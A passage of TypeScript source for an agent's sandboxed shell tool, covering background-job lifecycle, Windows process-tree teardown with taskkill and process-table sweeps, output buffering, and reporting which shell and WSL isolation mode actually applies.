  }

  /** Render a finished (or not yet finished) process the way `exec` has always rendered it. */
  private resultOf(proc: Proc, timedOut: boolean, maxOutput: number): SandboxResult {
    return {
      exitCode: timedOut ? 124 : (proc.exitCode ?? 1),
      stdout: this.takeOutput(proc.out, proc.outTruncated, maxOutput),
      stderr: this.takeOutput(proc.err, proc.errTruncated, maxOutput),
      timedOut,
      durationMs: Date.now() - proc.startedAt,
      ...(proc.codeExecution ? { codeExecution: proc.codeExecution } : {}),
      ...(proc.shellDialect ? { shellDialect: proc.shellDialect } : {}),
      ...(isolationInEffect(proc.isolation ?? null) ? { isolation: isolationInEffect(proc.isolation ?? null) } : {}),
    };
  }

  private takeOutput(chunks: Buffer[], truncated: boolean, maxOutput: number): string {
    let text = decodeConsoleOutput(Buffer.concat(chunks));
    if (truncated) text = text.slice(0, maxOutput) + '\n[output truncated]';
    return text;
  }

  /**
   * Name a process and make it addressable.
   *
   * Returns the id. The lifetime cap starts here rather than at spawn: a command that finishes
   * inside its wait cap was never a job, and a timer that outlives the command would keep the
   * event loop and an entry alive for nothing.
   */
  private registerJob(proc: Proc): string {
    this.jobSeq += 1;
    proc.id = `job_${this.jobSeq}`;
    proc.lifeTimer = setTimeout(() => {
      if (proc.status === 'running') this.killProcess(proc, 'lifetime');
    }, JOB_MAX_LIFETIME_MS);
    proc.lifeTimer.unref?.();
    this.jobs.set(proc.id, proc);
    return proc.id;
  }

  /**
   * Forget the oldest finished jobs so their output does not pin memory for the process lifetime.
   *
   * The `keep` window is what makes `shell_jobs` useful after the fact — "the build I started is
   * gone, what did it say?" — and it is deliberately not the capacity limit below: a finished job
   * holds no process, so it must not count against how many the session may RUN.
   */
  private reapJobs(): void {
    const finished = [...this.jobs.values()].filter((p) => p.status !== 'running');
    const keep = 20;
    for (const proc of finished.slice(0, Math.max(0, finished.length - keep))) {
      if (proc.lifeTimer) clearTimeout(proc.lifeTimer);
      this.jobs.delete(proc.id);
    }
  }

  /**
   * How many jobs are actually running.
   *
   * Only live processes count against `MAX_BACKGROUND_JOBS`. Counting finished ones looked
   * equivalent and was not: after eight commands had finished, every later command was refused for
   * capacity, and the message told the reader to free a slot that was already free. Found by the
   * unit tests, where a handful of short jobs was enough to wedge the whole session.
   */
  private liveJobCount(): number {
    let n = 0;
    for (const proc of this.jobs.values()) if (proc.status === 'running') n++;
    return n;
  }

  /**
   * Stop one job's process tree.
   *
   * ─────────────────────────────────────────────────────────────────────────────
   * ON WINDOWS THE TREE MUST BE KILLED FROM THE TOP, IN ONE ACTION.
   *
   * The process the sandbox holds is `powershell.exe`, which is the parent of a
   * `cmd.exe`, which is the parent of whatever the command actually started:
   *
   *     sandbox ── powershell.exe ── cmd.exe ── node / python / …
   *
   * `taskkill /T /F` walks that tree downward from a pid. Killing the held
   * process FIRST and then running `taskkill /T` walks a tree whose root no
   * longer exists, so it matches nothing and the children are left running with
   * no parent, no owner and no way to reach them by name — measured: a suite of
   * twelve killed jobs left twelve live process pairs behind, and every one of
   * them held both its output pipes and the working directory open.
   *
   * So the order is: `taskkill /T /F` while the tree is still rooted, and the
   * direct `kill()` only as the fallback for when `taskkill` itself fails.
   * ─────────────────────────────────────────────────────────────────────────────
   */
  private killProcess(proc: Proc, reason: SandboxJobKillReason): void {
    if (proc.killedBy) return;
    proc.killedBy = reason;
    proc.status = 'killed';
    const pid = proc.child.pid;
    if (!pid) {
      try { proc.child.kill('SIGKILL'); } catch { /* already gone */ }
      return;
    }
    if (!IS_WINDOWS) {
      try {
        // The child is spawned detached, so it leads its own process group: killing the group
        // takes the grandchildren with it, which killing the pid alone does not.
        process.kill(-pid, 'SIGKILL');
      } catch {
        try { proc.child.kill('SIGKILL'); } catch { /* already gone */ }
      }
      return;
    }
    /*
     * The kill is asynchronous on Windows, and it has to start with a read of the process table.
     *
     * The tree is captured BEFORE `taskkill` runs, while every link in it is still alive and
     * therefore still walkable. Afterwards the chain is no longer readable: `taskkill /T` reaps the
     * intermediates, and a surviving grandchild then points at a parent id that no longer resolves.
     * That pre-kill read is the only complete description of the tree that will ever exist, so it is
     * what the post-kill sweeps are checked against. Measured: without it, eight jobs stopped at once
     * left a `node -e "setInterval(...)"` that no later pass could attribute to its job.
     *
     * `killedBy`/`status` are already set above, so the job reads as killed immediately even though
     * the signal lands a table-read later; `killDone` is what callers await for the real end.
     */
    proc.killDone = (async () => {
      const trace = (m: string) => { if (process.env.SHE_TRACE_KILL) console.error(`[kill ${pid}] ${m}`); };
      trace('chain start');
      const known = new Set<number>([pid]);
      await SandboxShell.descendantsOf(pid, known);
      trace(`pre-snapshot known=${[...known].join(',')}`);
      try {
        /*
         * Kept, not unref'd, and kept on the record: `stopAll` waits for this helper, and the handle
         * must not let the process exit before the kill has landed. It lives for tens of milliseconds.
         */
        proc.killHelper = spawn('taskkill', ['/pid', String(pid), '/T', '/F'], { stdio: 'ignore', windowsHide: true });
      } catch {
        proc.killHelper = null;
      }
      if (!proc.killHelper) {
        // `taskkill` did not even start — the direct kill is then the best available.
        try { proc.child.kill(); } catch { /* already gone */ }
      }
      await this.completeKill(proc, known);
    })().catch(() => { /* nothing left to try */ });
  }

  /**
   * Wait until a job's process tree is really gone, not merely told to go.
   *
   * ─────────────────────────────────────────────────────────────────────────────
   * `taskkill /T` TAKES A SNAPSHOT, AND A SNAPSHOT CAN MISS A PROCESS.
   *
   * The tree is three deep and the interesting process is the last one:
   *
   *     sandbox ── powershell.exe ── cmd.exe ── node / python / …
   *
   * `taskkill /T` walks the descendant list once, then kills what it listed. A
   * grandchild created while that list is being built — which is exactly what
   * happens when the kill lands while `cmd.exe` is still starting the real
   * command — is not in it and is never killed. Measured: a file whose every
   * test passed left two live `cmd.exe`+`node` pairs behind, each holding its
   * own output pipes open (so the parent could not exit) and the temp directory
   * locked (so removing it failed with EBUSY).
   *
   * So after the batch kill, the descendants are re-read and anything still
   * alive is killed by pid. This works even though the root is already dead,
   * because Windows records the parent id a process was CREATED with and does
   * not rewrite it when the parent dies — the chain back to our root is still
   * walkable, which is precisely why the sweep can find what `/T` missed.
   * ─────────────────────────────────────────────────────────────────────────────
   */
  private async completeKill(proc: Proc, known: Set<number>): Promise<void> {
    const trace = (m: string) => { if (process.env.SHE_TRACE_KILL) console.error(`[completeKill ${proc.child.pid}] ${m}`); };
    trace(`start helper=${proc.killHelper ? 'yes' : 'no'} closed=${proc.closed} exited=${proc.exited}`);
    const helper = proc.killHelper;
    if (helper) {
      await Promise.race([
        new Promise<void>((resolve) => {
          helper.once('close', () => resolve());
          helper.once('error', () => resolve());
        }),
        new Promise<void>((resolve) => { setTimeout(resolve, 5_000).unref(); }),
      ]);
    }
    await this.untilEnded(proc, 5_000);

    /*
     * Converge rather than sweep once.
     *
     * A single sweep closes the window but does not close it completely: a grandchild created while
     * the SWEEP's own snapshot is being taken is missed for exactly the same reason it was missed by
     * `/T`. Measured — stopping eight jobs at once left one `node.exe` alive out of sixteen
     * processes, which is the load-dependent tail of the same race.
     *
     * So the sweep repeats until the descendant set is empty. It converges in practice because a
     * process tree only grows while the command is starting up; by the second pass the tree is
     * either gone or was never going to end on its own. The bound exists because a command that
     * spawns forever must not turn teardown into an infinite loop — at that point one pass per
     * attempt has been made and the remaining processes are the user's own to deal with.
     */
    if (!IS_WINDOWS) return;
    const root = proc.child.pid;
    if (!root) return;
    known.add(root);
    /*
     * Sweep until the tree is quiet twice in a row.
     *
     * One empty pass is not proof of an empty tree: a process created just after the table was read
     * is invisible to that read, so the run that found nothing is exactly the run that would have
     * missed the newcomer. Requiring a second quiet pass after a short pause is what makes "nothing
     * left" mean "nothing left that appeared while we were looking".
     *
     * The bound exists because a command that spawns forever must not turn teardown into an infinite
     * loop — by then the user's own process is the thing to deal with, not this function's.
     */
    let quiet = 0;
    let unreadable = 0;
    for (let attempt = 0; attempt < 6; attempt++) {
      const survivors = await SandboxShell.descendantsOf(root, known);
      trace(`pass ${attempt} survivors=${survivors === null ? 'UNREADABLE' : survivors.join(',')}`);
      /*
       * An unreadable table is NOT an empty tree. Counting it as quiet is how the sweep reported
       * success on a tree it had never seen; retrying is the only honest response, and the pass is
       * not counted as quiet either way.
       */
      if (survivors === null) {
        unreadable++;
        await new Promise<void>((resolve) => { setTimeout(resolve, 150); });
        continue;
      }
      if (survivors.length === 0) {
        quiet++;
        if (quiet >= 2) return;
        /*
         * Deliberately NOT unref'd, for the reason `idle` documents: on the confirmation pass the
         * tree is already gone, so this timer is the ONLY handle left. Unref'd, Node sees an empty
         * event loop and exits with `killDone` still pending — every test in the file then fails as
         * `cancelledByParent` ("Promise resolution is still pending but the event loop has already
         * resolved"), which says nothing about what actually went wrong.
         */
        await new Promise<void>((resolve) => { setTimeout(resolve, 80); });
        continue;
      }
      quiet = 0;
      await new Promise<void>((resolve) => {
        const swept = spawn(
          'taskkill',
          [...survivors.flatMap((p) => ['/pid', String(p)]), '/T', '/F'],
          { stdio: 'ignore', windowsHide: true },
        );
        swept.once('close', () => resolve());
        swept.once('error', () => resolve());
      });
    }
    /*
     * Out of attempts. Say so rather than returning quietly: the caller reports "killed" as a fact, so
     * a teardown that could not be confirmed has to leave a trace somewhere, and the log is the only
     * place a background cleanup can leave one.
     */
    console.warn(`[sandbox] 作业 ${proc.id} 的进程树${unreadable > 0 ? '在进程表读不到的情况下' : ''}未能确认清空，已放弃继续清理（root=${root}）。`);
  }

  /**
   * Every live process whose ancestry reaches `root`, or `null` when the process table could not be
   * read at all.
   *
   * That distinction is the whole point of the return type. An empty array means "the tree is gone"
   * and every caller acts on it by stopping; a table read that failed also produces zero rows, so
   * returning `[]` for both made an unreadable table indistinguishable from a clean one, and the
   * sweep would declare success on a tree it never looked at. Measured: the sweep reported nothing
   * left and stopped, twice in a row, while the orphan it was hunting was still running.
   *
   * Walks UP from each process rather than down from `root`, which is what makes the sweep work after
   * `taskkill /T` has already killed the intermediate processes: Windows records the parent id a
   * process was CREATED with and does not rewrite it when the parent dies, so a surviving grandchild
   * still points at its dead parent.
   *
   * `known` carries the rest of the answer. Walking up needs a live table entry for EVERY step, so a
   * chain is unreadable past the first ancestor that has already been REAPED — the link is gone and
   * no amount of retrying brings it back. So the caller keeps the set of pids it has already
   * established as descendants of this root, and a process whose chain breaks on one of those is ours
   * too. The set only grows, which is what makes the sweep converge.
   *
   * Known limit: a process whose entire ancestry was reaped before the FIRST pass was never observed
   * and so cannot be claimed. Nothing can recover that from the process table.
   */
  private static async descendantsOf(root: number, known: Set<number>): Promise<number[] | null> {
    /*
     * Windows-only by contract, stated in code rather than in prose.
     *
     * There is no process-table walk here for POSIX and there does not need to be: the child is
     * spawned detached, so `process.kill(-pid)` reaches the whole group and there is no window for a
     * missed descendant to survive in. Returning `null` — the "could not verify" answer, never read as
     * "clean" — keeps that honest if this is ever reached off Windows.
     */
    if (!IS_WINDOWS) return null;
    /*
     * `wmic` is the fast one and is present on every Windows this sandbox supports today, but it is
     * deprecated and absent on newer builds; the PowerShell query is the fallback so that verification
     * does not silently become "none" on a machine where it is missing.
     */
    let table = await SandboxShell.readProcessTable(
      'wmic',
      ['process', 'get', 'ProcessId,ParentProcessId', '/format:csv'],
    );
    if (!table) {
      table = await SandboxShell.readProcessTable('powershell.exe', [
        '-NoProfile',
        '-NonInteractive',
        '-Command',
        'Get-CimInstance Win32_Process | ForEach-Object { "$($_.ProcessId),$($_.ParentProcessId)" }',
      ]);
    }
    // Both methods down: unknown, and the caller must not read that as "clean".
    if (!table) return null;
    const parentOf = new Map<number, number>();
    for (const line of table.split('\n')) {
      const cells = line.trim().split(',');
      const ppid = Number(cells[cells.length - 2]);
      const pid = Number(cells[cells.length - 1]);
      if (Number.isInteger(ppid) && Number.isInteger(pid) && pid > 0) parentOf.set(pid, ppid);
    }
    /*
     * A parse that produced almost nothing is a broken read, not a quiet machine: a running Windows
     * always has dozens of processes, and every one of them is between us and the root. Treating a
     * truncated read as an empty table is the same failure as returning `[]` above, one level deeper.
     */
    if (parentOf.size < 8) return null;
    const out: number[] = [];
    for (const pid of parentOf.keys()) {
      /*
       * NOT skipped when `pid` is already in `known`. The set records what has been established as
       * ours, and a pid that is ours but still alive is exactly what this function exists to report —
       * skipping it is how the sweep came to announce an empty tree while the process it had just
       * identified was still running. Killing is idempotent, so re-reporting is harmless; the pass
       * after a successful kill simply does not see the pid any more.
       */
      if (pid === root || known.has(pid)) {
        // Still ours, and still alive if it is in the table at all: report it.
        if (pid !== root) out.push(pid);
        continue;
      }
      const seen = new Set<number>([pid]);
      let cur = pid;
      for (;;) {
        const up = parentOf.get(cur);
        /*
         * The chain ran out. Either it never reached us, or the step that would have proved it is a
         * pid that has already been reaped — `known` is the only thing that can still answer that.
         *
         * The residual risk is pid reuse inside the teardown window: if a pid in `known` has been
         * recycled by an unrelated process, that process's children are claimed here. The window is
         * about a second and Windows reuses a pid only after the counter wraps, so this is accepted
         * rather than solved — the alternative is leaking the process the sweep exists to catch.
         */
        if (up === undefined) {
          if (known.has(cur)) out.push(pid);
          break;
        }
        if (up === root || known.has(up)) { out.push(pid); break; }
        // `up === cur` and a cycle both mean the chain ended without reaching us.
        if (up === cur || seen.has(up)) break;
        seen.add(up);
        cur = up;
      }
    }
    // Widen the closure so the next pass can see through this one.
    for (const pid of out) known.add(pid);
    return out;
  }

  /** Run a process-table query. `null` on any failure, which callers read as "unknown", not "empty". */
  private static readProcessTable(bin: string, args: string[]): Promise<string | null> {
    return new Promise((resolve) => {
      execFile(bin, args, { windowsHide: true, timeout: 5_000, maxBuffer: 8 * 1024 * 1024 }, (err, stdout) =>
        resolve(err ? null : stdout));
    });
  }

  /**
   * Read a job's unread output, consuming it.
   *
   * `consuming: false` is the status-only view (`listJobs`), which must not eat the log.
   */
  private readJob(id: string, consuming: boolean, peek = false): SandboxJobView | null {
    const proc = this.jobs.get(id);
    if (!proc) return null;
    return this.viewOf(proc, { consuming, peek });
  }

  private viewOf(proc: Proc, opts: { consuming: boolean; peek?: boolean }): SandboxJobView {
    const view: SandboxJobView = {
      found: true,
      id: proc.id,
      command: proc.command,
      status: proc.status,
      exitCode: proc.status === 'running' ? null : proc.exitCode,
      elapsedMs: (proc.endedAt ?? Date.now()) - proc.startedAt,
      stdout: '',
      stderr: '',
      droppedBytes: 0,
      pendingBytes: proc.outBytes + proc.errBytes,
    };
    if (proc.killedBy) view.killedBy = proc.killedBy;
    if (proc.codeExecution) view.codeExecution = proc.codeExecution;
    /*
     * The dialect note is on every view too, and for the same reason as the boundary note below:
     * a `shell_wait` three calls later is read as a fresh result, and "the command running here is
     * not the command you wrote" is not something a later reader can re-derive.
     */
    if (proc.shellDialect) view.shellDialect = proc.shellDialect;
    /*
     * The boundary is reported on every view, including the status-only one: a `shell_jobs` listing
     * that omitted it would let a reader assume the wrong thing about a running job, and the note
     * costs one line.
     */
    const iso = isolationInEffect(proc.isolation ?? null);
    if (iso) view.isolation = iso;

    /*
     * Preview: decode what is buffered for display WITHOUT taking it.
     *
     * `startJob` waits briefly before answering so that a job which is already dead — a typo'd
     * command, a refused port — says so in the START answer instead of costing a second call to
     * discover. That answer shows the output it saw, and the ONLY question here is whether showing
     * it also consumes it.
     *
     * It used to. That made a fast job's whole output arrive in the start result and left
     * `shell_wait` answering `exit code: 0` with an empty body — but only on POSIX, where the
     * process prints inside the window. On Windows the wrapper chain (`powershell.exe` →
     * `cmd.exe` → the program) is slow enough that nothing had arrived when the window closed, so
     * the output was still pending and the wait delivered it. One code path, two contracts,
     * separated by how fast the host starts a process.
     *
     * So the preview does not consume: the bytes stay pending and the first `shell_wait` is the
     * delivery point on both platforms. The cost is that an immediately-chatty job shows its first
     * ~300ms in the start answer and again in the first wait; the alternative is losing the log
     * entirely, which is what this fixes.
     */
    if (opts.peek) {
      // Display only, so the incomplete-trailing-byte holdback is not applied to the buffer.
      const [safeOut] = splitCompleteUtf8(Buffer.concat(proc.out));
      const [safeErr] = splitCompleteUtf8(Buffer.concat(proc.err));
      view.stdout = decodeConsoleOutput(safeOut);
      view.stderr = decodeConsoleOutput(safeErr);
      return view;
    }

    if (!opts.consuming) return view;

    /*
     * Hold back a trailing incomplete UTF-8 sequence. Without this a chunk boundary inside a
     * Chinese character turns it into U+FFFD in the model's context — a character the program
     * never printed, presented as its output.
     */
    if (proc.status === 'running') {
      const [safeOut, heldOut] = splitCompleteUtf8(Buffer.concat(proc.out));
      const [safeErr, heldErr] = splitCompleteUtf8(Buffer.concat(proc.err));
      view.stdout = decodeConsoleOutput(safeOut);
      view.stderr = decodeConsoleOutput(safeErr);
      proc.out = heldOut.length ? [heldOut] : [];
      proc.err = heldErr.length ? [heldErr] : [];
      proc.outBytes = heldOut.length;
      proc.errBytes = heldErr.length;
    } else {
      view.stdout = decodeConsoleOutput(Buffer.concat(proc.out));
      view.stderr = decodeConsoleOutput(Buffer.concat(proc.err));
      proc.out = [];
      proc.err = [];
      proc.outBytes = 0;
      proc.errBytes = 0;
    }
    view.droppedBytes = proc.droppedBytes;
    proc.droppedBytes = 0;
    view.pendingBytes = proc.outBytes + proc.errBytes;
    return view;
  }

  /** Bound one job's unread output by dropping the oldest bytes. */
  private trimUnread(proc: Proc): void {
    let over = proc.outBytes + proc.errBytes - JOB_OUTPUT_CAP_BYTES;
    if (over <= 0) return;
    const droppedOut = this.dropFront(proc.out, over);
    proc.out = droppedOut.chunks;
    proc.outBytes = Math.max(0, proc.outBytes - droppedOut.dropped);
    over -= droppedOut.dropped;
    const droppedErr = this.dropFront(proc.err, over);
    proc.err = droppedErr.chunks;
    proc.errBytes = Math.max(0, proc.errBytes - droppedErr.dropped);
    const dropped = droppedOut.dropped + droppedErr.dropped;
    if (dropped <= 0) return;
    proc.droppedBytes += dropped;
    /*
     * The marker goes at the FRONT of what is left, where the missing bytes were. Appending it
     * would read as "this happened after the output below", which is the opposite of true.
     */
    const marker = Buffer.from(`\n[... 已丢弃 ${dropped} 字节较早的输出 ...]\n`);
    proc.out.unshift(marker);
    proc.outBytes += marker.length;
  }

  /** Drop up to `bytes` from the front of a chunk list, reporting how many went. */
  private dropFront(chunks: Buffer[], bytes: number): { chunks: Buffer[]; dropped: number } {
    let remaining = bytes;
    let dropped = 0;
    while (remaining > 0 && chunks.length > 0) {
      const head = chunks[0];
      if (head.length <= remaining) {
        chunks.shift();
        dropped += head.length;
        remaining -= head.length;
      } else {
        chunks[0] = head.subarray(remaining);
        dropped += remaining;
        remaining = 0;
      }
    }
    return { chunks, dropped };
  }

  /** Keep the last `JOB_TAIL_BYTES` of output for `pattern` matching. */
  private pushTail(proc: Proc, chunk: Buffer): void {
    proc.tail.push(chunk);
    proc.tailBytes += chunk.length;
    while (proc.tailBytes > JOB_TAIL_BYTES && proc.tail.length > 1) {
      proc.tailBytes -= proc.tail.shift()!.length;
    }
  }

  /**
   * Whether the recent output matches `pattern`.
   *
   * Matched against a rolling tail rather than only the unread bytes, so waiting for a line that
   * already scrolled past (a server's "listening on…") answers immediately instead of blocking
   * until the wait cap. The pattern is the caller's, and an invalid one is refused before this.
   */
  private matchesTail(proc: Proc, pattern: string): boolean {
    try {
      return new RegExp(pattern, 'm').test(decodeConsoleOutput(Buffer.concat(proc.tail)));
    } catch {
      return false;
    }
  }

  private wake(proc: Proc): void {
    for (const fn of [...proc.waiters]) fn();
    proc.waiters.clear();
  }

  /** Resolve on the next output, the job ending, or `ms` passing — whichever comes first. */
  private idle(proc: Proc, ms: number): Promise<void> {
    return new Promise((resolve) => {
      /*
       * Deliberately NOT unref'd. While a waiter is blocked, this timer is the only thing that will
       * wake it if the job produces no further output and never ends — an unref'd timer lets Node
       * see an empty event loop and exit with the promise still pending ("unsettled top-level
       * await"), which is how this was found: a short-lived wait script exited the process instead
       * of printing the job's last output.
       */
      const timer = setTimeout(() => { proc.waiters.delete(waker); resolve(); }, ms);
      const waker = () => { clearTimeout(timer); proc.waiters.delete(waker); resolve(); };
      proc.waiters.add(waker);
    });
  }

  private resolveShell(): string {
    const pref = this.config.shell;
    if (pref === 'auto') {
      return IS_WINDOWS ? 'cmd.exe' : '/bin/sh';
    }
    if (pref === 'cmd') return 'cmd.exe';
    if (pref === 'powershell') return 'powershell.exe';
    return pref;
  }

  /**
   * Whether a command in this workspace **really** goes through the boundary.
   *
   * This answers "does the requested mode resolve to a plan", and it is deliberately NOT
   * `this.config.isolation !== 'off'`. That test answers "what did the user ask for"; the question
   * here is "what will happen", and the two differ in exactly two cells.
   *
   * Cell one — `auto` on a machine where WSL is unusable. Measured (probe, `auto` + unmappable
   * workspace root):
   *
   *   planIsolation('auto', …) -> null         命令在主机上跑
   *   shellName()              -> bash -lc（WSL 隔离内）     ← 假的
   *   dialect()                -> posix        于是 cmd 的方言差异一条都不报
   *
   * So the description told the model "bash parses this" while `cmd.exe` parsed it, and switched off
   * the dialect disclosure that layer 4.3 exists to provide. With `off` as the default only a user
   * who explicitly asked for `auto` could reach that cell; with `auto` as the default every machine
   * without WSL would. Trading a recorded capability gap for an UNRECORDED dialect gap is the wrong
   * direction.
   *
   * Cell two — 最大授权（勾选「允许工作区外命令」+ 档位「所有」）on a machine where WSL *is* usable:
   * that tier asked for "就在这台电脑上跑", so `effectiveIsolation()` answers `off` and the honest
   * description is the host shell. Reporting `bash -lc（WSL 隔离内）` here was worse than cell one
   * because it was ALSO what made `ver` come back as `bash: ver: command not found` — a failure that
   * reads like a typo rather than like being inside a boundary.
   *
   * Both cells therefore read `effectiveIsolation()` rather than the raw mode.
   *
   * The probe result is memoised in `isolation.ts`, so this costs one `wsl.exe` per process — and the
   * server already probes at boot for the posture notice, so it is usually free by the time a
   * description is built.
   */
  private isolationApplies(): boolean {
    const r = planIsolation(this.effectiveIsolation(), this.workspaceRoot, this.workspaceRoot, this.config.wslDistro);
    return r !== null && !('error' in r);
  }

  /**
   * 这一档真的会用的隔离模式 —— 「最大授权」在这里让开。
   *
   * 为什么要有这个方法，而不是在三处各写一遍 `this.config.isolation`：`admit()` 决定怎么 spawn，
   * `isolationApplies()` 决定 `shellName()` / `dialect()` 怎么描述，`describeIsolation()` 报给界面。
   * 上一个同类 bug（第七轮：描述说 bash、其实 cmd.exe 在解析）就是这么来的 —— 描述与事实各算一遍，
   * 迟早有一次算得不一样。这里只留一个来源，其余都读它。
   *
   * 让开的**只有隔离**：审批、破坏性命令、工作区边界由 `outsideWorkspace` / `allowAllCommands` 管
   * （「所有」档早就放开了它们），命令白名单由 `allowedCommands` 管且不受影响 —— 那是用户单独打开的
   * 另一个 fail-closed 开关（见 `isCommandAllowed`）。
   */
  effectiveIsolation(): IsolationMode {
    return effectiveIsolationMode(this.config.isolation, {
      allowAllCommands: this.config.allowAllCommands,
      outsideWorkspace: this.config.outsideWorkspace,
    });
  }

  /**
   * 「最大授权」（勾选「允许工作区外命令」+ 档位「所有」）是不是正把隔离让开。
   *
   * 公开出去是为了让界面/评测能问"这条命令为什么没在隔离里跑"，而不是去猜 `config.isolation`。
   */
  isolationBypassedByGrant(): boolean {
    return isMaxGrant({
      allowAllCommands: this.config.allowAllCommands,
      outsideWorkspace: this.config.outsideWorkspace,
    });
  }

  /**
   * The shell a command will actually be parsed by — public because the `shell` tool's own
   * DESCRIPTION has to name it (评测 3b: 描述未标 shell 类型).
   *
   * A model cannot write for a shell it was not told about, and the cost of not saying is the whole
   * class of failure `detectShellDialectMismatch` exists to report after the fact. Telling it before
   * the call is the cheaper half of the same fix.
   *
   * Reports the isolation shell when the boundary **really applies**, because that is what runs:
   * `bash -lc` inside the namespace (see `buildConfinedScript`), where POSIX is the correct dialect
   * rather than a gap. When it does not apply it names the host shell — which is what actually parses
   * the command, including the `auto`-degraded case (see `isolationApplies`).
   *
   * The `wsl`-requested-but-unusable cell reports the host shell too, and that is not a dodge: no
   * command runs there (they are refused, see `planIsolation`), so the only true statement about
   * "what parses a command here" is the host shell. That the boundary could not be honoured is said
   * by `isolationNotice` and by the refusal itself, in their own channels.
   */
  shellName(): string {
    return this.isolationApplies() ? 'bash -lc（WSL 隔离内）' : this.resolveShell();
  }

  /** The language {shellName} speaks. `cmd` is the one with the gap table above. */
  dialect(): ShellDialect {
    if (this.isolationApplies()) return 'posix';
    // Strip the extension instead of naming it: `resolveShell()` may return a bare `cmd`, a
    // `cmd.exe`, or a full path to it, and all three speak the same dialect.
    const shell = this.resolveShell().toLowerCase().replace(/\.exe$/, '');
    if (shell === 'cmd') return 'cmd';
    if (shell.includes('powershell') || shell === 'pwsh') return 'powershell';
    return 'posix';
  }
}
